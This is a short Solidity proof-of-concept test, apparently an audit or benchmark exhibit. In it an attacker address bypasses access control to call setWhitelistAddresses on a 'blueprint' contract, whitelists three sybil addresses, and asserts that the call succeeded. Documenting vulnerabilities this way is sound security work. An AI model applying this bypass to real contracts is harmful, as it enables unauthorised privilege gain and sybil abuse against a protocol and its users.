// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9106_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(address(0xCAFE));
        _protocol(address(blueprint));

        address[] memory sybils = new address[](3);
        sybils[0] = address(0x1001);
        sybils[1] = address(0x1002);
        sybils[2] = address(0x1003);

        bytes memory data = abi.encodeWithSignature("setWhitelistAddresses(address[])", sybils);

        bool ok = _bypass("attackerBulkWhitelist", address(blueprint), data);
        assertTrue(ok, "attacker could not bulk whitelist sybils");

        assertTrue(blueprint.isWhitelistUser(sybils[0]), "sybil 0 not whitelisted");
        assertTrue(blueprint.isWhitelistUser(sybils[1]), "sybil 1 not whitelisted");
        assertTrue(blueprint.isWhitelistUser(sybils[2]), "sybil 2 not whitelisted");
    }
}
